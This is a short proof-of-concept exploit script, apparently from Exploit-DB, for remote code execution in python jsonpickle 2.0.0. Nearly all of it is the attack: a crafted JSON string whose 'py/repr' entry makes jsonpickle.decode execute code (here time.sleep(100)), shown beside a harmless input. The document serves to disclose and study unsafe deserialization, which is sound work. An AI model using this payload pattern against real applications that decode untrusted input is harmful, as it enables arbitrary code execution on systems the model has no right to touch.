# Exploit Title: python jsonpickle 2.0.0 - Remote Code Execution
# https://www.exploit-db.com/exploits/49585

import jsonpickle

safe = '{"1":"test"}'
malicious = '{"1": {"py/repr": "time/time.sleep(100)"}, "2": {"py/id": 67}}'

def some_parameter(d):
    return jsonpickle.decode(d)


test1 = some_parameter(safe)
test2 = some_parameter(malicious)